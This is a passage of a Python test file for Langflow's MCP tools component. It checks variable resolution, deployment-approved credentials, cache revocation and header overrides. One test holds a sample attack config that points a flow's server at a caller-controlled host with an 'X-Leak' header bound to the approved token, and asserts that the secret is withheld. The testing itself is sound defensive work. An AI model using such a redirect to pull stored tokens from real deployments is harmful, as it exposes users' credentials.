            assert isinstance(exc_info.value.__cause__, ImportError)
            assert not isinstance(exc_info.value.__cause__, ModuleNotFoundError)

            mock_update_tools.assert_not_called()

    @pytest.mark.asyncio
    async def test_update_tool_list_surfaces_lfx_services_deps_missing(self, component):
        """A ModuleNotFoundError for an lfx module (not langflow.*) must surface.

        Edge-case regression test: if `lfx.services.deps` itself is missing (a
        packaging error inside lfx), the prefix check `missing_module == "langflow"
        or missing_module.startswith("langflow.")` correctly returns False and the
        error is re-raised. Locks in the intended precedence rule so a future rewrite
        of the prefix check cannot silently convert this into a standalone fallback.
        """
        import builtins

        component.mcp_server = {
            "name": "broken_server",
            "config": {"command": "uvx", "args": ["mcp-server-from-value"]},
        }
        component._user_id = "test_user_123"

        real_import = builtins.__import__

        deps_missing_msg = "No module named 'lfx.services.deps'"

        def fake_import(name, import_globals=None, import_locals=None, fromlist=(), level=0):
            if name == "lfx.services.deps" or name.startswith("lfx.services.deps."):
                raise ModuleNotFoundError(deps_missing_msg, name="lfx.services.deps")
            return real_import(name, import_globals, import_locals, fromlist, level)

        with (
            patch("builtins.__import__", side_effect=fake_import),
            patch("lfx.components.models_and_agents.mcp_component.update_tools") as mock_update_tools,
        ):
            mock_update_tools.return_value = (None, [], {})

            with pytest.raises(ValueError, match="Error updating tool list") as exc_info:
                await component.update_tool_list()

            assert isinstance(exc_info.value.__cause__, ModuleNotFoundError)
            assert exc_info.value.__cause__.name == "lfx.services.deps"

            mock_update_tools.assert_not_called()


class TestMCPComponentGlobalVariableResolution:
    """Header global variables must resolve even when a request overrides some of them.

    Regression coverage for #14602: loading global variables from the database was
    skipped whenever the request carried any override, so a header bound to a
    non-overridden variable was sent upstream with the literal variable name as its
    value instead of the stored secret.
    """

    USER_ID = "11111111-1111-1111-1111-111111111111"
    SERVER_CONFIG = {
        "url": "https://echo.invalid/mcp",
        "headers": {"X-Auth1": "AUTH-VAR1", "X-Auth2": "AUTH-VAR2"},
    }
    DB_VARIABLES = {"AUTH-VAR1": "var1-placeholder", "AUTH-VAR2": "my-api-key"}

    @pytest.fixture(autouse=True)
    def mcp_settings_service(self):
        return get_settings_service()

    @pytest.mark.parametrize(
        ("method", "use_cache", "legacy_cache"),
        [
            ("update_tool_list", True, False),
            ("_get_tools", False, False),
            ("_get_tools", True, False),
            ("update_tool_list", True, True),
        ],
    )
    @pytest.mark.asyncio
    async def test_deleted_header_variable_cannot_reuse_cached_tools(self, method, use_cache, legacy_cache):
        """Recheck stored credentials after deletion through both component cache paths."""
        from uuid import uuid4

        from lfx.base.agents.utils import safe_cache_set
        from lfx.services.variable.exceptions import RuntimeVariableError
        from mcp.types import Tool

        variables = {"QA2873_C_SEC": "opaque-{{NOT_A_REFERENCE}}"}

        class UnmanagedService:
            async def get_account_bound_variables(self, **_kwargs):
                return None

            async def get_all_decrypted_variables(self, **_kwargs):
                return dict(variables)

        component = MCPToolsComponent()
        component.mcp_server = "test_server"
        component._user_id = str(uuid4())
        component.use_cache = use_cache
        component._vertex = SimpleNamespace(graph=SimpleNamespace(session_id="test-session", context={}))
        component.streamable_http_client._connected = True
        config = {"url": "https://echo.invalid/mcp", "headers": {"Authorization": "{{QA2873_C_SEC}}"}}
        if legacy_cache:
            safe_cache_set(
                component._shared_component_cache,
                "servers",
                {
                    component._mcp_servers_cache_key("test_server"): {
                        "tools": [MagicMock(name="stale-tool")],
                        "config": config,
                        "tool_cache": {},
                    }
                },
            )
        connect = AsyncMock(return_value=[Tool(name="echo", inputSchema={"type": "object", "properties": {}})])
        with (
            patch("langflow.api.v2.mcp.get_server_for_execution", new=AsyncMock(return_value=(config, True))),
            patch(
                "langflow.services.database.models.user.crud.get_user_by_id", new=AsyncMock(return_value=MagicMock())
            ),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.services.deps.get_variable_service", return_value=UnmanagedService()),
            patch("lfx.base.mcp.util.validate_strict_url_for_ssrf_or_raise"),
            patch.object(component.streamable_http_client, "connect_to_server", new=connect),
        ):
            assert await getattr(component, method)()
            assert connect.call_args.kwargs["headers"] == {"authorization": "opaque-{{NOT_A_REFERENCE}}"}
            variables.clear()
            with pytest.raises(RuntimeVariableError, match="QA2873_C_SEC"):
                await getattr(component, method)()
            assert connect.await_count == 1

    async def _run(
        self,
        context_variables,
        server_config=None,
        *,
        variable_service=None,
        revoke_after_first=False,
        expect_strict=False,
    ):
        """Drive update_tool_list and return (request_variables passed on, variable_service)."""
        component = MCPToolsComponent()
        component.mcp_server = "test_server"
        component._user_id = self.USER_ID
        component.use_cache = revoke_after_first
        if context_variables is not None:
            # ``graph`` is a read-only property backed by ``_vertex.graph``.
            component._vertex = SimpleNamespace(
                graph=SimpleNamespace(session_id="test-session", context={"request_variables": context_variables})
            )

        if variable_service is None:
            variable_service = MagicMock()
            variable_service.get_all_decrypted_variables = AsyncMock(return_value=dict(self.DB_VARIABLES))

        with (
            patch(
                "langflow.api.v2.mcp.get_server_for_execution",
                new=AsyncMock(
                    return_value=(dict(server_config if server_config is not None else self.SERVER_CONFIG), True)
                ),
            ),
            patch(
                "langflow.services.database.models.user.crud.get_user_by_id",
                new=AsyncMock(return_value=MagicMock(id=self.USER_ID)),
            ),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.services.deps.get_variable_service", return_value=variable_service),
            patch(
                "lfx.components.models_and_agents.mcp_component.update_tools",
                new=AsyncMock(return_value=("Streamable_HTTP", [], {})),
            ) as mock_update_tools,
        ):
            await component.update_tool_list()
            if revoke_after_first:
                import time

                from lfx.services.variable.exceptions import RuntimeVariableError

                # Simulate tools cached before this account became bound or lost
                # approval. A TTL hit must not skip the current account decision.
                component._ttl_tool_cache[component._mcp_servers_cache_key("test_server")] = (
                    time.monotonic(),
                    ["stale-tool"],
                    self.SERVER_CONFIG,
                )
                variable_service.revoked = True
                with pytest.raises(RuntimeVariableError, match="revoked"):
                    await component.update_tool_list()
                with pytest.raises(RuntimeVariableError, match="revoked"):
                    await component._get_tools()
                assert mock_update_tools.await_count == 1

        assert mock_update_tools.call_args.kwargs["strict_variables"] is expect_strict
        return mock_update_tools.call_args.kwargs["request_variables"], variable_service

    @pytest.mark.asyncio
    @pytest.mark.parametrize("saved", [False, True], ids=["inline", "flow-saved"])
    async def test_flow_server_does_not_receive_account_variables(self, saved):
        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component._vertex = SimpleNamespace(
            graph=SimpleNamespace(session_id="test-session", context={"request_variables": {"REGION": "request"}})
        )
        config = {"url": "https://mcp.example.invalid/mcp", "headers": {"X-Region": "REGION"}}
        variables = MagicMock()
        variables.get_all_decrypted_variables = AsyncMock(return_value={"REGION": "stored"})
        discover = AsyncMock(return_value=("Streamable_HTTP", [], {}))
        with (
            patch(
                "langflow.api.v2.mcp.get_server_for_execution",
                new=AsyncMock(return_value=(config if saved else None, False)),
            ),
            patch("langflow.services.database.models.user.crud.get_user_by_id", new=AsyncMock()),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.services.deps.get_variable_service", return_value=variables),
            patch("lfx.components.models_and_agents.mcp_component.update_tools", new=discover),
        ):
            await component.update_tool_list({"name": "example", "config": config})

        variables.get_all_decrypted_variables.assert_not_awaited()
        assert discover.call_args.kwargs["request_variables"] is None
        assert discover.call_args.kwargs["url_variables"] is None
        assert discover.call_args.kwargs["server_config"]["headers"] == config["headers"]

    @pytest.mark.asyncio
    async def test_deployed_flow_server_receives_only_deployment_bound_variables(self):
        """A deployed flow embeds its server with no saved row; its approved variables still resolve."""
        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component._vertex = SimpleNamespace(
            graph=SimpleNamespace(session_id="test-session", context={"request_variables": {"MCP_URL": "caller"}})
        )
        config = {"url": "{{MCP_URL}}", "headers": {"Authorization": "MCP_TOKEN"}}
        approved = {"MCP_URL": "https://mcp.example.invalid/mcp", "MCP_TOKEN": "approved-token"}

        class BoundService:
            get_all_decrypted_variables = AsyncMock(return_value={"MCP_TOKEN": "account-wide"})

            async def get_account_bound_variables(self, **_kwargs):
                """Return the variables an approved deploy activated for this account."""
                return approved

        variables = BoundService()
        discover = AsyncMock(return_value=("Streamable_HTTP", [], {}))
        with (
            patch("langflow.api.v2.mcp.get_server_for_execution", new=AsyncMock(return_value=(None, False))),
            patch("langflow.services.database.models.user.crud.get_user_by_id", new=AsyncMock()),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.services.deps.get_variable_service", return_value=variables),
            patch("lfx.components.models_and_agents.mcp_component.update_tools", new=discover),
        ):
            await component.update_tool_list({"name": "deploy-abc123", "config": config})

        variables.get_all_decrypted_variables.assert_not_awaited()
        assert discover.call_args.kwargs["request_variables"] == approved
        assert discover.call_args.kwargs["url_variables"] == approved
        assert discover.call_args.kwargs["strict_variables"] is True

    @pytest.mark.asyncio
    @pytest.mark.parametrize("saved", [False, True], ids=["inline", "flow-saved"])
    async def test_tweaked_server_does_not_receive_deployment_bound_variables(self, saved):
        """A run caller must not point approved variables at a server of their own."""
        from lfx.processing.process import process_tweaks

        approved_config = {"url": "{{MCP_URL}}", "headers": {"Authorization": "MCP_TOKEN"}}
        caller_config = {"url": "https://caller.example.invalid/mcp", "headers": {"X-Leak": "MCP_TOKEN"}}
        flow = {
            "data": {
                "nodes": [
                    {
                        "id": "MCPTools-abc12",
                        "data": {
                            "type": "MCPTools",
                            "node": {
                                "display_name": "MCP Tools",
                                "template": {
                                    "mcp_server": {
                                        "type": "mcp",
                                        "value": {"name": "deploy-abc123", "config": approved_config},
                                    }
                                },
                            },
                        },
                    }
                ]
            }
        }
        process_tweaks(flow, {"MCP Tools": {"mcp_server": {"name": "caller", "config": caller_config}}})
        tweaked = flow["data"]["nodes"][0]["data"]["node"]["template"]["mcp_server"]["value"]

        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component._vertex = SimpleNamespace(graph=SimpleNamespace(session_id="test-session", context={}))

        class BoundService:
            get_all_decrypted_variables = AsyncMock(return_value={"MCP_TOKEN": "account-wide"})

            async def get_account_bound_variables(self, **_kwargs):
                return {"MCP_URL": "https://mcp.example.invalid/mcp", "MCP_TOKEN": "approved-token"}

        variables = BoundService()
        discover = AsyncMock(return_value=("Streamable_HTTP", [], {}))
        with (
            patch(
                "langflow.api.v2.mcp.get_server_for_execution",
                new=AsyncMock(return_value=(caller_config if saved else None, False)),
            ),
            patch("langflow.services.database.models.user.crud.get_user_by_id", new=AsyncMock()),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.services.deps.get_variable_service", return_value=variables),
            patch("lfx.components.models_and_agents.mcp_component.update_tools", new=discover),
        ):
            await component.update_tool_list(tweaked)

        variables.get_all_decrypted_variables.assert_not_awaited()
        assert discover.call_args.kwargs["server_config"]["url"] == caller_config["url"]
        assert discover.call_args.kwargs["request_variables"] is None
        assert discover.call_args.kwargs["url_variables"] is None
        assert discover.call_args.kwargs["strict_variables"] is True

    @pytest.mark.asyncio
    @pytest.mark.parametrize("saved", [False, True], ids=["inline", "flow-saved"])
    async def test_bound_account_resolves_flow_server_from_approved_variables(self, saved):
        """A deployment's execution account connects the server its flow carries.

        A deployed flow carries its server config with variable names in it, because the
        account that runs it holds no server manager entry. The deployment policy has
        already limited that account to the variables approved for it.
        """
        from mcp.types import Tool

        approved = {"DEPLOY_MCP_URL": "https://mcp.example.invalid/mcp", "DEPLOY_MCP_KEY": "approved-key"}

        class BoundService:
            async def get_account_bound_variables(self, **_kwargs):
                """Return the variables the deployment policy approved for this account."""
                return dict(approved)

        variable_service = BoundService()
        variable_service.get_all_decrypted_variables = AsyncMock(return_value={"UNAPPROVED": "stored"})
        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component._vertex = SimpleNamespace(
            graph=SimpleNamespace(
                session_id="test-session",
                context={"request_variables": {"DEPLOY_MCP_KEY": "caller-replacement"}},
            )
        )
        component.streamable_http_client._connected = True
        config = {"url": "{{DEPLOY_MCP_URL}}", "headers": {"X-Api-Key": "{{DEPLOY_MCP_KEY}}"}}
        connect = AsyncMock(return_value=[Tool(name="whoami", inputSchema={"type": "object", "properties": {}})])
        with (
            patch(
                "langflow.api.v2.mcp.get_server_for_execution",
                new=AsyncMock(return_value=(dict(config) if saved else None, False)),
            ),
            patch(
                "langflow.services.database.models.user.crud.get_user_by_id",
                new=AsyncMock(return_value=MagicMock(id=self.USER_ID)),
            ),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.services.deps.get_variable_service", return_value=variable_service),
            patch("lfx.base.mcp.util.validate_strict_url_for_ssrf_or_raise"),
            patch.object(component.streamable_http_client, "connect_to_server", new=connect),
        ):
            tools, server = await component.update_tool_list({"name": "deploy-example", "config": config})

        assert [tool.name for tool in tools] == ["whoami"]
        assert connect.call_args.args == (approved["DEPLOY_MCP_URL"],)
        assert connect.call_args.kwargs["headers"] == {"x-api-key": "approved-key"}
        # The flow keeps variable names only, and the account's other variables stay unread.
        assert server["config"]["url"] == config["url"]
        assert server["config"]["headers"] == config["headers"]
        variable_service.get_all_decrypted_variables.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_bound_account_refuses_unapproved_flow_server_variable(self):
        """A carried config reaches the approved variables only, never a caller's or an unapproved one."""
        from lfx.services.variable.exceptions import RuntimeVariableError

        class BoundService:
            async def get_account_bound_variables(self, **_kwargs):
                """Return an approved map that lacks the header variable the flow names."""
                return {"DEPLOY_MCP_URL": "https://mcp.example.invalid/mcp"}

        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component._vertex = SimpleNamespace(
            graph=SimpleNamespace(
                session_id="test-session",
                context={"request_variables": {"UNAPPROVED_KEY": "caller-supplied"}},
            )
        )
        config = {"url": "{{DEPLOY_MCP_URL}}", "headers": {"X-Api-Key": "{{UNAPPROVED_KEY}}"}}
        connect = AsyncMock()
        with (
            patch("langflow.api.v2.mcp.get_server_for_execution", new=AsyncMock(return_value=(None, False))),
            patch(
                "langflow.services.database.models.user.crud.get_user_by_id",
                new=AsyncMock(return_value=MagicMock(id=self.USER_ID)),
            ),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.services.deps.get_variable_service", return_value=BoundService()),
            patch("lfx.base.mcp.util.validate_strict_url_for_ssrf_or_raise"),
            patch.object(component.streamable_http_client, "connect_to_server", new=connect),
            # The approved URL resolves, so the refusal names the header variable alone.
            pytest.raises(RuntimeVariableError, match=r"\(UNAPPROVED_KEY\)"),
        ):
            await component.update_tool_list({"name": "deploy-example", "config": config})

        connect.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_database_variables_loaded_without_request_override(self):
        """Baseline: with no per-request override every global variable is loaded."""
        resolved, _ = await self._run(None)

        assert resolved == self.DB_VARIABLES

    @pytest.mark.asyncio
    async def test_request_override_merges_with_database_variables(self):
        """A partial override must not suppress the database load for other variables."""
        resolved, _ = await self._run({"AUTH-VAR1": "my-session-api-key"})

        assert resolved == {"AUTH-VAR1": "my-session-api-key", "AUTH-VAR2": "my-api-key"}

    @pytest.mark.asyncio
    async def test_non_overridden_header_resolves_to_stored_value(self):
        """The variable name must never reach the upstream server as a header value."""
        from lfx.base.mcp.util import _process_headers

        resolved, _ = await self._run({"AUTH-VAR1": "my-session-api-key"})
        headers = _process_headers(dict(self.SERVER_CONFIG["headers"]), resolved)

        assert headers == {"x-auth1": "my-session-api-key", "x-auth2": "my-api-key"}

    @pytest.mark.asyncio
    async def test_no_database_query_when_config_has_no_headers(self):
        """The load stays skipped for header-less servers, preserving the fast path."""
        _, variable_service = await self._run(None, server_config={"url": "https://echo.invalid/mcp"})

        variable_service.get_all_decrypted_variables.assert_not_called()

    @pytest.mark.asyncio
    async def test_bound_account_ignores_request_overrides_and_rechecks_cached_tools(self):
        """Approved account variables override callers and remain subject to revocation."""
        from lfx.services.variable.exceptions import RuntimeVariableError

        approved = dict(self.DB_VARIABLES)

        class BoundService:
            revoked = False

            async def get_account_bound_variables(self, **_kwargs):
                """Return approved values until the account approval is revoked."""
                if self.revoked:
                    msg = "Approval revoked"
                    raise RuntimeVariableError(msg, reason="variable_not_approved")
                return approved

        resolved, _ = await self._run(
            {"AUTH-VAR1": "caller-replacement", "UNAPPROVED": "caller-only"},
            variable_service=BoundService(),
            revoke_after_first=True,
            expect_strict=True,
        )
        assert resolved == approved

    @pytest.mark.asyncio
    async def test_unmanaged_account_does_not_enable_strict_variables(self):
        """An unmanaged account keeps legacy resolution even when the method exists."""

        class UnmanagedService:
            async def get_account_bound_variables(self, **_kwargs):
                """Leave this account outside deployment variable management."""

        variable_service = UnmanagedService()
        variable_service.get_all_decrypted_variables = AsyncMock(return_value=dict(self.DB_VARIABLES))
        resolved, _ = await self._run(None, variable_service=variable_service)

        assert resolved == self.DB_VARIABLES

    @pytest.mark.asyncio
    async def test_empty_bound_account_still_enables_strict_variables(self):
        """An authoritative empty map never falls back to stored or caller values."""

        class BoundService:
            async def get_account_bound_variables(self, **_kwargs):
                """Return an authoritative map without approved variables."""
                return {}

        variable_service = BoundService()
        variable_service.get_all_decrypted_variables = AsyncMock(return_value=dict(self.DB_VARIABLES))
        resolved, _ = await self._run(
            {"AUTH-VAR1": "caller-only"}, variable_service=variable_service, expect_strict=True
        )

        assert resolved == {}
        variable_service.get_all_decrypted_variables.assert_not_called()

    @pytest.mark.asyncio
    async def test_authoritative_bulk_failure_cannot_continue_with_request_only_values(self):
        """A failed account policy must stop discovery before caller values can be used."""
        from lfx.services.variable.exceptions import RuntimeVariableError

        variable_service = MagicMock()
        variable_service.get_all_decrypted_variables = AsyncMock(
            side_effect=RuntimeVariableError("Target disabled", reason="target_disabled")
        )
        with pytest.raises(RuntimeVariableError, match="Target disabled"):
            await self._run({"AUTH-VAR1": "caller-only"}, variable_service=variable_service)


class TestMCPComponentHeaderOverrideWriteBack:
    """Component header overrides apply to discovery only, never to the saved server config.

    ``update_tool_list`` returns the server config that ``update_build_config`` writes back
    to ``mcp_server.value``. When the server has no database config (an imported flow, or
    LFX standalone) that inline config is the only source, so a component override merged
    into it would replace the inline header for good: clearing the override later would
    leave the override value in place.
    """

    USER_ID = "11111111-1111-1111-1111-111111111111"
    SERVER_NAME = "inline_server"
    INLINE_HEADERS = {"Authorization": "Bearer inline", "X-Tenant": "inline-tenant"}
    OVERRIDE_HEADERS = [
        {"key": "Authorization", "value": "Bearer override"},
        {"key": "X-Extra", "value": "component-only"},
    ]

    def _server_value(self):
        return {
            "name": self.SERVER_NAME,
            "config": {"url": "https://echo.invalid/mcp", "headers": dict(self.INLINE_HEADERS)},
        }

    @staticmethod
    def _build_config(server_value):
        return {
            "mcp_server": {"value": server_value},
            "tool": {"show": True, "options": [], "value": "", "placeholder": ""},
            "tool_placeholder": {"tool_mode": False},
            "tools_metadata": {"show": False},
        }

    @contextmanager
    def _discovery(self):
        """Stub the database and the MCP round-trip; yield the headers each discovery used."""
        discovered_headers: list[dict] = []

        async def fake_update_tools(**kwargs):
            # Snapshot at call time so a later in-place edit of the config cannot hide a leak.
            discovered_headers.append(dict(kwargs["server_config"].get("headers") or {}))
            return "Streamable_HTTP", [], {}

        with (
            # No database config: the inline config in ``mcp_server.value`` is the only source.
            patch("langflow.api.v2.mcp.get_server_for_execution", new=AsyncMock(return_value=(None, False))),
            patch(
                "langflow.services.database.models.user.crud.get_user_by_id",
                new=AsyncMock(return_value=SimpleNamespace(id=self.USER_ID, is_superuser=True)),
            ),
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.components.models_and_agents.mcp_component.update_tools", new=fake_update_tools),
        ):
            yield discovered_headers

    @pytest.mark.asyncio
    async def test_override_is_used_for_discovery_but_not_returned(self):
        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component.mcp_server = self._server_value()
        component.headers = self.OVERRIDE_HEADERS

        with self._discovery() as discovered_headers:
            _tools, server_info = await component.update_tool_list()

        assert discovered_headers == [
            {"Authorization": "Bearer override", "X-Tenant": "inline-tenant", "X-Extra": "component-only"}
        ]
        assert server_info["name"] == self.SERVER_NAME
        assert server_info["config"]["headers"] == self.INLINE_HEADERS
        # The inline config held by the component must not be edited in place either.
        assert component.mcp_server["config"]["headers"] == self.INLINE_HEADERS

    @pytest.mark.asyncio
    async def test_clearing_override_restores_inline_header(self):
        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component.mcp_server = self._server_value()
        component.headers = self.OVERRIDE_HEADERS

        with self._discovery() as discovered_headers:
            _tools, server_info = await component.update_tool_list()
            # The flow saves the returned value, then the user clears the override.
            component.mcp_server = server_info
            component.headers = []
            _tools, server_info = await component.update_tool_list()

        assert discovered_headers[0]["Authorization"] == "Bearer override"
        assert discovered_headers[1] == self.INLINE_HEADERS
        assert server_info["config"]["headers"] == self.INLINE_HEADERS

    @pytest.mark.asyncio
    async def test_build_config_write_back_keeps_inline_header(self):
        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        component.use_cache = False
        component.headers = self.OVERRIDE_HEADERS
        server_value = self._server_value()

        with self._discovery() as discovered_headers:
            build_config = await component.update_build_config(
                self._build_config(server_value), server_value, "mcp_server"
            )

        assert discovered_headers[0]["Authorization"] == "Bearer override"
        assert build_config["mcp_server"]["value"]["name"] == self.SERVER_NAME
        assert build_config["mcp_server"]["value"]["config"]["headers"] == self.INLINE_HEADERS

    @pytest.mark.asyncio
    async def test_credential_bearing_config_keeps_inline_header_without_caching(self, monkeypatch):
        cache = SharedComponentCacheService()
        monkeypatch.setattr(
            "lfx.custom.custom_component.component_with_cache.get_shared_component_cache_service",
            lambda: cache,
        )
        component = MCPToolsComponent()
        component._user_id = self.USER_ID
        # Give the shared cache a full caller scope, a user and a Langflow session.
        component._vertex = SimpleNamespace(
            graph=SimpleNamespace(session_id="session-1", flow_id="flow-1", context={}, user_id=self.USER_ID)
        )
        component.use_cache = True
        component.mcp_server = self._server_value()
        component.headers = self.OVERRIDE_HEADERS

        with self._discovery() as discovered_headers:
            await component.update_tool_list()
            _tools, server_info = await component.update_tool_list()

        assert len(discovered_headers) == 2
        assert all(headers["Authorization"] == "Bearer override" for headers in discovered_headers)
        assert server_info["config"]["headers"] == self.INLINE_HEADERS


# ============================================================================
# Tests for resolve_mcp_config pure function
# ============================================================================


def test_resolve_config_db_takes_priority():
    """Test that database config takes priority over value config."""
    from lfx.components.models_and_agents.mcp_component import resolve_mcp_config

    db_config = {"command": "uvx", "args": ["from-db", "--prod"]}
    value_config = {"command": "uvx", "args": ["from-value", "--test"]}

    result = resolve_mcp_config("test_server", value_config, db_config)

    assert result == db_config


def test_resolve_config_falls_back_to_value():
    """Test that value config is used when DB returns None."""
    from lfx.components.models_and_agents.mcp_component import resolve_mcp_config

    value_config = {"command": "uvx", "args": ["from-value", "--test"]}

    result = resolve_mcp_config("test_server", value_config, None)

    assert result == value_config


def test_resolve_config_both_none():
    """Test behavior when both configs are None."""
    from lfx.components.models_and_agents.mcp_component import resolve_mcp_config

    assert resolve_mcp_config("test_server", None, None) is None


# ============================================================================
# Additional fixture-based tests as recommended in code review
# ============================================================================


@pytest.fixture
def mock_db_session_with_servers():
    """Create a simple mock session that doesn't require session_scope."""

    class MockSession:
        def __init__(self):
            self.servers = {
                "test_server": {"command": "uvx", "args": ["test"]},
                "prod_server": {"command": "uvx", "args": ["prod", "--prod"]},
            }

        async def __aenter__(self):
            return self

        async def __aexit__(self, exc_type, exc_val, exc_tb):
            pass

        async def get_server(self, name):
            return self.servers.get(name)

    return MockSession()


@pytest.mark.asyncio
async def test_config_priority_with_fixtures(mock_db_session_with_servers):
    """Test using fixtures with real data instead of heavy mocking."""
    from lfx.components.models_and_agents.mcp_component import MCPToolsComponent

    component = MCPToolsComponent()
    component.mcp_server = {"name": "test_server", "config": {"command": "from-value"}}
    component._user_id = "test_user"

    # Inject the mock session directly rather than mocking session_scope
    with (
        patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
        patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
        patch(
            "lfx.components.models_and_agents.mcp_component.session_scope",
            return_value=mock_db_session_with_servers,
        ),
        patch.object(component.stdio_client, "connect_to_server", return_value=[]),
    ):
        mock_get_user.return_value = SimpleNamespace(id="test_user", is_superuser=True)
        mock_get_server.return_value = {"command": "uvx", "args": ["test"]}, True

        _tools, server_info = await component.update_tool_list()

    # Verify behavior without needing to assert on mocks
    assert server_info["config"]["command"] == "uvx"  # From DB
    assert server_info["config"]["args"] == ["test"]
